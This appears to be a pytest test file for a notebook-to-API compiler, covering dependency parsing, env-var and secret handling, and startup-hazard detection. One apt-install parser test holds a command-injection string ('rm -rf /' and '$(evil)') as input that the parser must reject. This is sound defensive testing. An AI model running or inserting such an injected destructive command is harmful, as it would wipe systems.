    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    import sys
    saved_path = list(sys.path)
    try:
        exec(module_source, namespace)
        assert namespace["run"](4) == 11
    finally:
        sys.path[:] = saved_path
        sys.modules.pop("helpers", None)
        sys.modules.pop("pkg", None)


def test_compile_without_local_modules_adds_no_path_prelude_and_inspect_hides_them(tmp_path):
    from backend.compiler import compile_notebook
    from backend.inspector import inspect_notebook_data

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, "def run(a: int) -> int:\n    return a\n")
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    assert "_nb_sys" not in (out / "runtime" / "notebook_module.py").read_text()

    (tmp_path / "helpers.py").write_text("")
    _write_notebook_importing(notebook, "import helpers\n\ndef run(a: int) -> int:\n    return a\n")
    assert "helpers" not in inspect_notebook_data(str(notebook))["dependencies"]


def test_find_data_files_ships_only_existing_files_inside_the_notebook_directory(tmp_path):
    from backend.compiler import find_data_files

    (tmp_path / "sales.csv").write_text("a\n1\n")
    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "cfg.json").write_text("{}")
    (tmp_path.parent / "outside.csv").write_text("x\n")
    cells = [
        "import pandas as pd\n"
        "a = pd.read_csv('sales.csv')\n"
        "b = open('data/cfg.json').read()\n"
        "c = pd.read_csv('missing.csv')\n"
        "d = pd.read_csv('../outside.csv')\n"
        "e = pd.read_csv('data')\n"
    ]

    found = find_data_files(tmp_path / "nb.ipynb", cells)

    assert found == {
        "sales.csv": tmp_path / "sales.csv",
        "data/cfg.json": tmp_path / "data" / "cfg.json",
    }
    assert find_data_files(None, cells) == {}


def test_find_data_files_stops_at_the_size_cap(tmp_path, monkeypatch):
    import backend.compiler as compiler_module

    monkeypatch.setattr(compiler_module, "MAX_SHIPPED_DATA_BYTES", 10)
    (tmp_path / "small.csv").write_text("12345")
    (tmp_path / "big.csv").write_text("x" * 50)
    cells = ["import pandas as pd\npd.read_csv('big.csv')\npd.read_csv('small.csv')\n"]

    assert list(compiler_module.find_data_files(tmp_path / "nb.ipynb", cells)) == ["small.csv"]


def test_import_time_hazards_skip_files_that_will_ship_but_keep_missing_ones(tmp_path):
    from backend.compiler import _find_import_time_hazards

    (tmp_path / "sales.csv").write_text("a\n1\n")
    cells = ["import pandas as pd\npd.read_csv('sales.csv')\npd.read_csv('missing.csv')\ninput()\n"]
    notebook = tmp_path / "nb.ipynb"

    without_path = _find_import_time_hazards(cells)
    with_path = _find_import_time_hazards(cells, notebook)

    assert len(without_path) == 3
    assert [(h["kind"], h["path"]) for h in with_path] == [("file_read", "missing.csv"), ("input", None)]


def test_compile_ships_import_time_data_files_and_restores_the_working_directory(tmp_path, monkeypatch):
    from backend.compiler import compile_notebook

    (tmp_path / "numbers.txt").write_text("41\n")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "BASE = int(open('numbers.txt').read())\n\n"
        "def bump(a: int) -> int:\n    return BASE + a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "numbers.txt").read_text() == "41\n"
    source = (out / "runtime" / "notebook_module.py").read_text()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.chdir(elsewhere)
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec(source, namespace)

    assert namespace["bump"](1) == 42
    assert Path.cwd() == elsewhere.resolve()


def test_find_notebook_env_vars_reads_every_literal_access_form():
    from backend.compiler import _find_notebook_env_vars

    cells = [
        "import os\nfrom os import environ, getenv\n"
        "A = os.environ['API_KEY']\n"
        "B = os.environ.get('MODEL')\n"
        "C = os.getenv('REGION', 'us')\n"
        "D = os.getenv('TIMEOUT', None)\n"
        "E = environ['TOKEN']\n"
        "F = getenv('EXTRA', default='x')\n"
        "G = os.environ['NOTEBOOK_API_KEY']\n"
        "H = os.environ[dynamic_name]\n"
        "os.environ['WRITTEN'] = '1'\n"
        "def f():\n    return os.environ['API_KEY'] + os.getenv('INSIDE')\n",
        "def broken(:\n",
    ]

    assert _find_notebook_env_vars(cells) == [
        {"name": "API_KEY", "required": True},
        {"name": "EXTRA", "required": False},
        {"name": "INSIDE", "required": True},
        {"name": "MODEL", "required": True},
        {"name": "REGION", "required": False},
        {"name": "TIMEOUT", "required": True},
        {"name": "TOKEN", "required": True},
    ]


def test_compile_lists_notebook_env_vars_in_compose_env_example_and_inspect(tmp_path):
    from backend.compiler import compile_notebook
    from backend.inspector import inspect_notebook_data

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os\nKEY = os.environ['OPENAI_API_KEY']\nREGION = os.getenv('REGION', 'us')\n\n"
        "def run(a: int) -> int:\n    return a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    compose = (out / "docker-compose.yml").read_text()
    assert "      - OPENAI_API_KEY\n" in compose
    assert "      - REGION\n" in compose
    yaml = pytest.importorskip("yaml")
    assert "OPENAI_API_KEY" in yaml.safe_load(compose)["services"]["out"]["environment"]

    env_example = (out / ".env.example").read_text()
    assert "# required\nOPENAI_API_KEY=\n" in env_example
    assert "# REGION=\n" in env_example

    names = [e["name"] for e in inspect_notebook_data(str(notebook))["notebook_env_vars"]]
    assert names == ["OPENAI_API_KEY", "REGION"]


def test_compose_and_env_example_are_unchanged_without_notebook_env_vars():
    from backend.generator.docker_generator import docker_compose_content, env_example_content

    env_vars = [{"name": "NOTEBOOK_API_X", "default": "1", "description": "x"}]

    assert docker_compose_content("pkg", env_vars) == docker_compose_content("pkg", env_vars, [])
    assert env_example_content(env_vars) == env_example_content(env_vars, None)
    assert "Read by the notebook" not in env_example_content(env_vars)


def test_import_time_hazards_cover_more_readers_and_path_read_text(tmp_path):
    from backend.compiler import _find_import_time_hazards, find_data_files

    cells = [
        "import pandas as pd, pathlib\n"
        "from pathlib import Path\n"
        "a = pd.read_xml('feed.xml')\n"
        "b = pd.read_orc('t.orc')\n"
        "c = Path('notes.txt').read_text()\n"
        "d = pathlib.Path('blob.bin').read_bytes()\n"
        "e = keras.models.load_model('model.h5')\n"
        "f = text_obj.read_text('utf-8')\n"
        "g = Path(some_var).read_text()\n"
        "h = Path('x.txt').read_text(encoding='utf-8')\n"
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["call"], h["path"]) for h in hazards] == [
        ("pd.read_xml", "feed.xml"),
        ("pd.read_orc", "t.orc"),
        ("read_text", "notes.txt"),
        ("read_bytes", "blob.bin"),
        ("load_model", "model.h5"),
        ("read_text", "x.txt"),
    ]

    for name in ("feed.xml", "notes.txt", "model.h5"):
        (tmp_path / name).write_text("x")
    shipped = find_data_files(tmp_path / "nb.ipynb", cells)
    assert sorted(shipped) == ["feed.xml", "model.h5", "notes.txt"]


def test_kubernetes_manifest_reads_notebook_env_vars_from_the_secret():
    yaml = pytest.importorskip("yaml")
    from backend.generator.kubernetes_generator import kubernetes_manifest_content

    manifest = kubernetes_manifest_content(
        "pkg", [], None,
        notebook_env_vars=[
            {"name": "OPENAI_API_KEY", "required": True},
            {"name": "REGION", "required": False},
        ],
    )

    deployment = next(d for d in yaml.safe_load_all(manifest) if d["kind"] == "Deployment")
    env = {e["name"]: e for e in deployment["spec"]["template"]["spec"]["containers"][0]["env"]}
    required = env["OPENAI_API_KEY"]["valueFrom"]["secretKeyRef"]
    optional = env["REGION"]["valueFrom"]["secretKeyRef"]
    assert required == {"name": "pkg-secrets", "key": "OPENAI_API_KEY"}
    assert optional == {"name": "pkg-secrets", "key": "REGION", "optional": True}
    assert "--from-literal=OPENAI_API_KEY=<value>" in manifest
    assert "Optional keys the notebook reads" in manifest and "REGION" in manifest.split("apiVersion")[0]


def test_kubernetes_manifest_is_unchanged_without_notebook_env_vars():
    from backend.generator.kubernetes_generator import kubernetes_manifest_content

    assert kubernetes_manifest_content("pkg", []) == kubernetes_manifest_content("pkg", [], None, [])


def test_compile_and_read_notebook_env_vars_feed_the_kubernetes_manifest(tmp_path):
    yaml = pytest.importorskip("yaml")
    from backend.compiler import compile_notebook, read_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import os\nKEY = os.environ['DB_URL']\n\ndef run(a: int) -> int:\n    return a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert read_notebook_env_vars(out) == [{"name": "DB_URL", "required": True}]
    assert read_notebook_env_vars(tmp_path / "missing") == []
    deployment = next(
        d for d in yaml.safe_load_all((out / "kubernetes.yaml").read_text()) if d["kind"] == "Deployment"
    )
    names = [e["name"] for e in deployment["spec"]["template"]["spec"]["containers"][0]["env"]]
    assert "DB_URL" in names


def test_pip_install_specs_reads_pip_magic_and_shell_lines():
    from backend.compiler import _pip_install_specs
    from backend.parser.notebook_parser import strip_magic_commands

    raw = (
        "%pip install -q \"pandas>=1.0\" seaborn\n"
        "!pip install --upgrade numpy==1.26.0 -r requirements.txt --index-url https://x/simple scipy\n"
        "!python -m pip install seaborn==0.13.0 ./local_pkg git+https://github.com/o/r.git\n"
        "! pip3 install Pillow  # imaging\n"
        "!pip install seaborn\n"
        "!pip uninstall -y torch\n"
        "!pip list\n"
        "x = 1\n"
    )

    specs = _pip_install_specs([strip_magic_commands(raw)])

    assert specs == [
        "pandas>=1.0", "seaborn==0.13.0", "numpy==1.26.0", "scipy",
        "git+https://github.com/o/r.git", "Pillow",
    ]


def test_pip_install_specs_ignores_lines_inside_strings():
    from backend.compiler import _pip_install_specs

    cell = 'DOC = """\n# !pip install not-a-real-dep\n"""\n# !pip install real-dep\n'

    assert _pip_install_specs([cell]) == ["real-dep"]


def test_explicit_requirements_include_pip_installs_but_directives_win_and_never_conflict():
    from backend.compiler import _extract_explicit_requirements

    cells = [
        "# notebook-to-api: requires pandas==2.0.0\n# !pip install pandas==1.5.0 tqdm\n",
        "# !pip install numpy==1.24.0\n# !pip install numpy==1.26.0\n",
    ]

    assert _extract_explicit_requirements(cells) == ["pandas==2.0.0", "tqdm", "numpy==1.24.0"]


def test_compile_pins_packages_named_only_in_pip_install_cells(tmp_path):
    from backend.compiler import compile_notebook

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "%pip install -q python-slugify tqdm\n\ndef run(a: int) -> int:\n    return a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    requirements = (out / "requirements.txt").read_text().splitlines()
    assert "python-slugify" in requirements and "tqdm" in requirements


def test_writefile_modules_recovers_module_sources_from_commented_cells():
    from backend.compiler import _writefile_modules
    from backend.parser.notebook_parser import strip_magic_commands

    cells = [
        strip_magic_commands("%%writefile helpers.py\ndef twice(x):\n\n    return x * 2\n"),
        strip_magic_commands("%%writefile -a helpers.py\nTHREE = 3\n"),
        strip_magic_commands("%%writefile sub/other.py\nX = 1\n"),
        strip_magic_commands("%%writefile data.csv\na,b\n"),
        strip_magic_commands("%%writefile replaced.py\nA = 1\n"),
        strip_magic_commands("%%writefile replaced.py\nA = 2\n"),
        "x = 1\n",
    ]

    modules = _writefile_modules(cells)

    assert sorted(modules) == ["helpers", "replaced"]
    assert modules["helpers"] == "def twice(x):\n\n    return x * 2\nTHREE = 3\n"
    assert modules["replaced"] == "A = 2\n"
    compile(modules["helpers"], "helpers.py", "exec")


def test_compile_ships_writefile_modules_and_their_dependencies(tmp_path):
    import nbformat
    from backend.compiler import compile_notebook

    notebook = nbformat.v4.new_notebook()
    notebook.cells = [
        nbformat.v4.new_code_cell(
            "%%writefile mathlib.py\nimport yaml\n\ndef twice(x):\n    return x * 2\n"
        ),
        nbformat.v4.new_code_cell(
            "import mathlib\n\ndef run(a: int) -> int:\n    return mathlib.twice(a)\n"
        ),
    ]
    path = tmp_path / "nb.ipynb"
    with open(path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)
    out = tmp_path / "out"

    compile_notebook(str(path), str(out))

    assert (out / "runtime" / "mathlib.py").read_text().startswith("import yaml")
    requirements = (out / "requirements.txt").read_text().splitlines()
    assert "mathlib" not in requirements
    assert any(line.startswith("PyYAML") for line in requirements)
    assert "_nb_sys.path.insert" in (out / "runtime" / "notebook_module.py").read_text()


def test_writefile_module_wins_over_a_stale_file_on_disk(tmp_path):
    from backend.compiler import find_local_modules

    (tmp_path / "helpers.py").write_text("OLD = 1\n")

    found = find_local_modules(
        tmp_path / "nb.ipynb", {"helpers"}, ["# %%writefile helpers.py\n# NEW = 2\n"]
    )

    assert found == {"helpers": "NEW = 2\n"}


def test_google_namespace_imports_resolve_to_their_real_distributions():
    from backend.parser.ast_parser import extract_imports_from_code, google_distribution_for_module

    code = (
        "import google.generativeai as genai\n"
        "from google.cloud import storage\n"
        "from google.cloud.bigquery_storage import BigQueryReadClient\n"
        "from google.protobuf import json_format\n"
        "from google.oauth2 import service_account\n"
        "from google import genai as newgenai\n"
        "from google.colab import drive, userdata\n"
        "import google\n"
        "import numpy\n"
    )

    imports = extract_imports_from_code(code)
    assert "google" not in imports
    assert {"google-generativeai", "protobuf", "google-auth", "google-genai", "numpy"} <= imports
    assert "google-cloud-bigquery-storage" in imports
    assert not any("colab" in name for name in imports)
    assert google_distribution_for_module("google.adk.agents") == "google-adk"
    assert google_distribution_for_module("google.cloud") is None
    assert google_distribution_for_module("google") is None


def test_compile_pins_the_real_google_distribution(tmp_path):
    from backend.compiler import compile_notebook

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import google.generativeai as genai\nfrom google.colab import userdata\n\n"
        "def run(a: int) -> int:\n    return a\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    names = [line.split("==")[0] for line in (out / "requirements.txt").read_text().splitlines()]
    assert "google-generativeai" in names
    assert "google" not in names


def test_import_time_hazards_flag_google_colab_imports():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines

    cells = [
        "import os\nfrom google.colab import auth, userdata\n",
        "import google.colab.output\nfrom google import colab\n"
        "from google.cloud import storage\nimport google.generativeai\n",
        "def f():\n    from google.colab import auth\n",
        "if __name__ == '__main__':\n    from google.colab import files\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["cell"], h["line"]) for h in hazards] == [
        ("colab_import", "import google.colab", 1, 2),
        ("colab_import", "import google.colab.output", 2, 1),
        ("colab_import", "import google.colab", 2, 2),
    ]
    lines = startup_warning_lines({"import_time_hazards": hazards})
    assert "only exists inside Google Colab" in lines[0]
    assert "Cell 1, line 2" in lines[0]


def test_env_magic_values_reads_assignments_and_ignores_queries_and_strings():
    from backend.compiler import _env_magic_values
    from backend.parser.notebook_parser import strip_magic_commands

    raw = (
        "%env REGION=eu-west-1\n"
        "%env TOKEN abc def\n"
        "%env QUERY_ONLY\n"
        "%set_env LEVEL=debug\n"
        "%env REGION=us-east-1\n"
        'DOC = """\n%env IN_STRING=1\n"""\n'
    )

    assert _env_magic_values([strip_magic_commands(raw)]) == {
        "REGION": "us-east-1", "TOKEN": "abc def", "LEVEL": "debug",
    }


def test_compile_applies_env_magics_with_setdefault_and_they_satisfy_required_reads(
    tmp_path, monkeypatch
):
    from backend.compiler import compile_notebook, read_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "%env MODEL_NAME=small\nimport os\nNAME = os.environ['MODEL_NAME']\n"
        "OTHER = os.environ['STILL_REQUIRED']\n\ndef run(a: int) -> str:\n    return NAME\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    source = (out / "runtime" / "notebook_module.py").read_text()
    monkeypatch.setenv("MODEL_NAME", "placeholder")
    monkeypatch.delenv("MODEL_NAME")  # restored to unset at teardown
    monkeypatch.setenv("STILL_REQUIRED", "x")
    namespace = {}
    exec(source, namespace)
    assert namespace["NAME"] == "small"

    monkeypatch.setenv("MODEL_NAME", "from-deployment")
    namespace = {}
    exec(source, namespace)
    assert namespace["NAME"] == "from-deployment"

    assert read_notebook_env_vars(out) == [
        {"name": "MODEL_NAME", "required": False},
        {"name": "STILL_REQUIRED", "required": True},
    ]


def test_colab_userdata_imports_are_supported_other_colab_imports_still_hazards():
    from backend.compiler import _find_import_time_hazards

    supported = ["from google.colab import userdata\nimport google.colab.userdata\n"
                 "from google.colab.userdata import get\n"]
    mixed = ["from google.colab import output, userdata\n"]
    other = ["from google.colab import output\n"]

    assert _find_import_time_hazards(supported) == []
    assert [h["call"] for h in _find_import_time_hazards(mixed)] == ["import google.colab"]
    assert len(_find_import_time_hazards(other)) == 1


def test_colab_userdata_shim_reads_secrets_from_the_environment(monkeypatch):
    import sys
    from backend.compiler import _COLAB_USERDATA_SHIM, _uses_colab_userdata

    assert _uses_colab_userdata(["from google.colab import userdata\n"])
    assert not _uses_colab_userdata(["from google.colab import output\n", "x = 1\n"])

    saved = {k: sys.modules.get(k) for k in ("google", "google.colab", "google.colab.userdata")}
    for key in saved:
        sys.modules.pop(key, None)
    try:
        monkeypatch.setenv("COLAB_TEST_SECRET", "s3cret")
        monkeypatch.delenv("COLAB_TEST_MISSING", raising=False)
        namespace = {}
        exec(_COLAB_USERDATA_SHIM + "from google.colab import userdata\n", namespace)
        userdata = namespace["userdata"]

        assert userdata.get("COLAB_TEST_SECRET") == "s3cret"
        with pytest.raises(userdata.SecretNotFoundError, match="COLAB_TEST_MISSING"):
            userdata.get("COLAB_TEST_MISSING")
    finally:
        for key, module in saved.items():
            sys.modules.pop(key, None)
            if module is not None:
                sys.modules[key] = module


def test_compile_with_colab_userdata_starts_and_lists_its_secrets_as_env_vars(
    tmp_path, monkeypatch
):
    import sys
    from backend.compiler import compile_notebook, read_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from google.colab import userdata\nKEY = userdata.get('COLAB_E2E_KEY')\n\n"
        "def run(a: int) -> str:\n    return KEY\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    assert read_notebook_env_vars(out) == [{"name": "COLAB_E2E_KEY", "required": True}]

    saved = {k: sys.modules.get(k) for k in ("google", "google.colab", "google.colab.userdata")}
    for key in saved:
        sys.modules.pop(key, None)
    try:
        monkeypatch.setenv("COLAB_E2E_KEY", "abc")
        namespace = {}
        exec((out / "runtime" / "notebook_module.py").read_text(), namespace)
        assert namespace["run"](1) == "abc"
    finally:
        for key, module in saved.items():
            sys.modules.pop(key, None)
            if module is not None:
                sys.modules[key] = module


def test_run_magic_scripts_lists_relative_py_targets_only():
    from backend.compiler import _run_magic_scripts
    from backend.parser.notebook_parser import strip_magic_commands

    raw = (
        "%run helper.py\n%run -i ./sub/tool.py arg1 arg2\n%run other.ipynb\n"
        "%run /abs/x.py\n%run ../up.py\n%run helper.py\n"
        'DOC = """\n%run in_string.py\n"""\n'
    )

    assert _run_magic_scripts([strip_magic_commands(raw)]) == ["helper.py", "sub/tool.py"]


def test_compile_ships_run_scripts_and_executes_them_in_the_notebook_namespace(tmp_path):
    from backend.compiler import compile_notebook

    (tmp_path / "defs.py").write_text("BASE = LIMIT * 2\n\ndef scale(x):\n    return x * BASE\n")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "LIMIT = 5\n%run defs.py\n\ndef run(a: int) -> int:\n    return scale(a)\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert (out / "runtime" / "defs.py").exists()
    source = (out / "runtime" / "notebook_module.py").read_text()
    assert "_nb_run_script('defs.py')" in source
    namespace = {"__file__": str(out / "runtime" / "notebook_module.py")}
    exec(source, namespace)
    assert namespace["run"](3) == 30
    assert "__builtins__" in namespace and namespace["BASE"] == 10


def test_run_magic_without_a_shipped_script_stays_a_comment(tmp_path):
    from backend.compiler import compile_notebook

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook, "%run missing.py\n\ndef run(a: int) -> int:\n    return a\n"
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    source = (out / "runtime" / "notebook_module.py").read_text()
    assert "_nb_run_script(" not in source
    assert "# %run missing.py" in source


def test_import_time_hazards_flag_calls_that_never_return():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines

    cells = [
        "import gradio as gr, uvicorn, time\n"
        "demo = gr.Interface(fn=lambda x: x, inputs='text', outputs='text')\n"
        "demo.launch()\n"
        "uvicorn.run(app, port=8000)\n"
        "app.run(debug=True)\n"
        "time.sleep(300)\n"
        "time.sleep(2)\n"
        "root.mainloop()\n",
        "def serve():\n    demo.launch()\n",
        "if __name__ == '__main__':\n    demo.launch()\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["line"]) for h in hazards] == [
        ("blocking_call", "demo.launch", 3),
        ("blocking_call", "uvicorn.run", 4),
        ("blocking_call", "app.run", 5),
        ("blocking_call", "time.sleep", 6),
        ("blocking_call", "root.mainloop", 8),
    ]
    assert "never returns" in startup_warning_lines({"import_time_hazards": hazards[:1]})[0]


def test_apt_install_packages_reads_shell_install_lines_safely():
    from backend.compiler import _apt_install_packages
    from backend.parser.notebook_parser import strip_magic_commands

    raw = (
        "!apt-get install -y libgl1 libglib2.0-0\n"
        "!sudo apt install -qq poppler-utils=22.12.0-2\n"
        "!apt-get update && apt-get install -y ignored-after-operator\n"
        "!apt-get install -y good-pkg && apt-get install -y later-pkg\n"
        "!apt-get install -y 'bad;rm -rf /' $(evil) UpperCase libgl1\n"
        "!apt-get remove -y something\n"
        'DOC = """\n!apt-get install -y in-string\n"""\n'
    )

    assert _apt_install_packages([strip_magic_commands(raw)]) == [
        "libgl1", "libglib2.0-0", "poppler-utils=22.12.0-2", "good-pkg",
    ]


def test_compile_adds_notebook_apt_installs_to_the_dockerfile(tmp_path):
    from backend.compiler import _extract_explicit_apt_packages, compile_notebook

    cells = ["# notebook-to-api: apt-requires libpq-dev\n# !apt-get install -y libgl1 libpq-dev\n"]
    assert _extract_explicit_apt_packages(cells) == ["libpq-dev", "libgl1"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook, "!apt-get install -y libgl1\n\ndef run(a: int) -> int:\n    return a\n"
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    assert "libgl1" in (out / "Dockerfile").read_text()


def test_import_time_hazards_flag_shell_fetch_lines_that_never_ran_in_the_app():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines
    from backend.parser.notebook_parser import strip_magic_commands

    raw = (
        "!wget -q https://example.com/data.zip -O data.zip\n"
        "!unzip -o data.zip\n"
        "! sudo git clone https://example.com/r.git\n"
        "!ls -la\n"
        "!pip install tqdm\n"
        "!echo wget\n"
        'DOC = """\n!curl https://in-string\n"""\n'
        "!curl -O https://example.com/m.bin\n"
    )

    hazards = _find_import_time_hazards([strip_magic_commands(raw)])

    assert [(h["kind"], h["call"], h["line"]) for h in hazards] == [
        ("shell_command", "!wget", 1),
        ("shell_command", "!unzip", 2),
        ("shell_command", "!git", 3),
        ("shell_command", "!curl", 10),
    ]
    assert "won't exist" in startup_warning_lines({"import_time_hazards": hazards[:1]})[0]


def test_percent_percent_file_alias_ships_modules_like_writefile():
    from backend.compiler import _writefile_modules
    from backend.parser.notebook_parser import strip_magic_commands

    cells = [
        strip_magic_commands("%%file helpers.py\nA = 1\n"),
        strip_magic_commands("%%file -a helpers.py\nB = 2\n"),
        strip_magic_commands("%%python3\ndef not_a_module():\n    pass\n"),
    ]

    assert _writefile_modules(cells) == {"helpers": "A = 1\nB = 2\n"}


def test_compile_with_kaggle_secrets_starts_lists_secrets_and_skips_the_bogus_requirement(
    tmp_path, monkeypatch
):
    import sys
    from backend.compiler import compile_notebook, read_notebook_env_vars

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from kaggle_secrets import UserSecretsClient\n"
        "KEY = UserSecretsClient().get_secret('KAGGLE_E2E_KEY')\n\n"
        "def run(a: int) -> str:\n    return KEY\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    names = [line.split("==")[0] for line in (out / "requirements.txt").read_text().splitlines()]
    assert "kaggle_secrets" not in names and "kaggle-secrets" not in names
    assert read_notebook_env_vars(out) == [{"name": "KAGGLE_E2E_KEY", "required": True}]

    saved = sys.modules.pop("kaggle_secrets", None)
    monkeypatch.chdir(os.getcwd())  # the failing import below stops inside the notebook's private working folder
    try:
        monkeypatch.setenv("KAGGLE_E2E_KEY", "abc")
        namespace = {}
        source = (out / "runtime" / "notebook_module.py").read_text()
        exec(source, namespace)
        assert namespace["run"](1) == "abc"

        monkeypatch.delenv("KAGGLE_E2E_KEY")
        sys.modules.pop("kaggle_secrets", None)
        with pytest.raises(Exception, match="KAGGLE_E2E_KEY"):
            exec(source, {})
    finally:
        sys.modules.pop("kaggle_secrets", None)
        if saved is not None:
            sys.modules["kaggle_secrets"] = saved


def test_kaggle_secrets_shim_only_added_when_the_notebook_imports_it():
    from backend.compiler import _uses_kaggle_secrets

    assert _uses_kaggle_secrets(["import kaggle_secrets\n"])
    assert _uses_kaggle_secrets(["from kaggle_secrets import UserSecretsClient\n"])
    assert not _uses_kaggle_secrets(["import os\n", "x = 'kaggle_secrets'\n"])


def test_import_time_hazards_flag_getpass_and_notebook_login():
    from backend.compiler import _find_import_time_hazards
    from backend.inspector import startup_warning_lines

    cells = [
        "import getpass\nfrom getpass import getpass as ask\nfrom huggingface_hub import notebook_login\n"
        "key = getpass.getpass('API key: ')\n"
        "other = getpass('again: ')\n"
        "third = ask('x')\n"
        "notebook_login()\n"
        "def f():\n    return getpass.getpass()\n"
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["line"]) for h in hazards] == [
        ("input", "getpass.getpass", 4),
        ("input", "getpass", 5),
        ("input", "ask", 6),
        ("blocking_call", "notebook_login", 7),
        ("request_input", "getpass.getpass", 9),
    ]
    assert "getpass.getpass() waits on stdin" in startup_warning_lines(
        {"import_time_hazards": hazards[:1]}
    )[0]


def test_import_time_hazards_see_through_import_aliases():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import time as t\nimport getpass as gp\nimport uvicorn as uv\n"
        "from getpass import getpass as ask\nfrom time import sleep\n"
        "from numpy import load\nfrom pandas import read_csv as rc\n"
        "t.sleep(120)\n"
        "gp.getpass()\n"
        "ask('key: ')\n"
        "sleep(90)\n"
        "sleep(1)\n"
        "uv.run(app)\n"
        "arr = load('weights.npy')\n"
        "df = rc('sales.csv')\n"
        "def f():\n    ask('inside a function')\n"
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["path"]) for h in hazards] == [
        ("blocking_call", "t.sleep", None),
        ("input", "gp.getpass", None),
        ("input", "ask", None),
        ("blocking_call", "sleep", None),
        ("blocking_call", "uv.run", None),
        ("file_read", "load", "weights.npy"),
        ("file_read", "rc", "sales.csv"),
        ("request_input", "ask", None),
    ]


def test_unaliased_hazard_detection_is_unchanged_by_alias_resolution():
    from backend.compiler import _find_import_time_hazards

    cells = ["import pandas as pd\ndf = pd.read_csv('a.csv')\nx = input()\nopen('b.txt').read()\n"]

    assert [(h["kind"], h["call"]) for h in _find_import_time_hazards(cells)] == [
        ("file_read", "pd.read_csv"), ("input", "input"), ("file_read", "open"),
    ]


def test_debugger_calls_are_reported_at_module_level_and_inside_functions():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import pdb\nimport ipdb as dbg\nfrom IPython import embed\n"
        "from IPython.core.debugger import set_trace\n"
        "breakpoint()\n"
        "pdb.set_trace()\n"
        "embed()\n"
        "if __name__ == '__main__':\n    breakpoint()\n",
        "def predict(x):\n    dbg.set_trace()\n    def inner():\n        set_trace()\n    return x\n"
        "class Model:\n    def score(self):\n        breakpoint()\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["cell"], h["line"], h.get("function")) for h in hazards] == [
        ("debugger_call", "breakpoint", 1, 5, None),
        ("debugger_call", "pdb.set_trace", 1, 6, None),
        ("debugger_call", "embed", 1, 7, None),
        ("debugger_call", "dbg.set_trace", 2, 2, "predict"),
        ("debugger_call", "set_trace", 2, 4, "predict"),
        ("debugger_call", "breakpoint", 2, 8, "score"),
    ]


def test_non_debugger_lookalikes_are_not_reported():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import mylib\nmylib.set_trace()\nembed = lambda: 1\nembed()\n"
        "def f(breakpoint):\n    return breakpoint\n"
        "def g(obj):\n    obj.breakpoint()\n",
    ]

    assert _find_import_time_hazards(cells) == []


def test_debugger_hazard_wording_distinguishes_startup_and_request_hangs():
    from backend.inspector import startup_warning_lines

    lines = startup_warning_lines({"import_time_hazards": [
        {"kind": "debugger_call", "call": "breakpoint", "path": None, "cell": 1, "line": 3},
        {"kind": "debugger_call", "call": "pdb.set_trace", "path": None, "cell": 2, "line": 4,
         "function": "predict"},
    ]})

    assert lines[0].startswith("Cell 1, line 3: `breakpoint()` opens an interactive debugger")
    assert lines[0].endswith("-- the app will hang on startup")
    assert lines[1].endswith("-- every call to predict() will hang")


def test_module_level_process_exit_calls_are_reported_but_not_inside_functions():
    from backend.compiler import _find_import_time_hazards

    cells = [
        "import sys\nimport os as o\nfrom sys import exit as bail\n"
        "if df_empty:\n    sys.exit('no data')\n"
        "quit()\n"
        "bail(1)\n"
        "raise SystemExit(2)\n"
        "if __name__ == '__main__':\n    sys.exit(main())\n",
        "def predict(x):\n    if x is None:\n        raise SystemExit\n    o._exit(1)\n",
    ]

    hazards = _find_import_time_hazards(cells)

    assert [(h["kind"], h["call"], h["cell"], h["line"], h.get("function")) for h in hazards] == [
        ("exit_call", "sys.exit", 1, 5, None),
        ("exit_call", "quit", 1, 6, None),
